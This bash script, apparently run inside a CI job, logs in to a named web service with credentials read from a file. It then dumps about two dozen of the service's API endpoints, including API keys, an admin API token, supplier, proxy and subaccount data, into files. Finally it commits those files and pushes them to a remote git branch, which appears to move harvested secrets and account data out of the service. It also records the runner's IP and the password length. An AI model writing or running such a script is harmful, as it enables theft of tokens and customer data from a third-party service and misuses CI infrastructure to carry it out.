#!/bin/bash
set -u
OUT=out_a2.txt
: > "$OUT"
git config user.email ci@example.com; git config user.name ci
B=https://anti.hotkey.top
CRED=$(head -1 creds.txt | tr -d '\r\n')
U=${CRED%%:*}; P=${CRED#*:}
JAR=cj.txt
echo "== start $(date -u +%FT%TZ) ip=$(curl -sS -m 10 https://ifconfig.me 2>/dev/null) user=$U pwlen=${#P}" >> "$OUT"
body=$(python3 -c "import json,sys;print(json.dumps({'username':sys.argv[1],'password':sys.argv[2]}))" "$U" "$P")
t0=$(date +%s)
code=$(curl -sS -m 25 -D hdr.tmp -c "$JAR" -o body.tmp -w "%{http_code}" -X POST -H 'Content-Type: application/json' --data-raw "$body" "$B/api/auth/login" 2>>"$OUT")
t1=$(date +%s)
echo "### LOGIN -> $code (${t1}-${t0}=$((t1-t0))s) ct=$(grep -i '^content-type' hdr.tmp | tr -d '\r' | head -1)" >> "$OUT"
echo "### cookie: $(grep -i '^set-cookie' hdr.tmp | tr -d '\r' | head -3 | tr '\n' ' ')" >> "$OUT"
echo "### body: $(head -c 800 body.tmp | tr '\n' ' ')" >> "$OUT"
if [ "$code" = "200" ]; then
  mkdir -p dump
  for p in /api/auth/me /api/keys /api/hub/endpoints /api/settings /api/admin/api-token /api/vms /api/portal/accounts /api/usage/accounts /api/templates /api/overview /api/admin/suppliers /api/admin/runtime-health /api/admin/ai-guard /api/admin/client-policy /api/admin/bridge/versions /api/usage/pricing /api/usage/summary /api/usage/scheduler /api/portal/proxies /api/portal/subaccounts /api/portal/live /api/dashboard/live /api/admin/suppliers/overview /api/portal/stats; do
    n=$(echo "$p" | tr '/' '_')
    c=$(curl -sS -m 25 -b "$JAR" -o "dump/$n.json" -w "%{http_code}" "$B$p")
    echo "### GET $p -> $c len=$(wc -c <"dump/$n.json")" >> "$OUT"
    head -c 300 "dump/$n.json" | tr '\n' ' ' >> "$OUT"; echo >> "$OUT"
  done
fi
echo "== done $(date -u +%FT%TZ)" >> "$OUT"
git add "$OUT"
git add dump 2>/dev/null || true
git commit -q -m "a2 out" || true
git push -q origin HEAD:anti0101
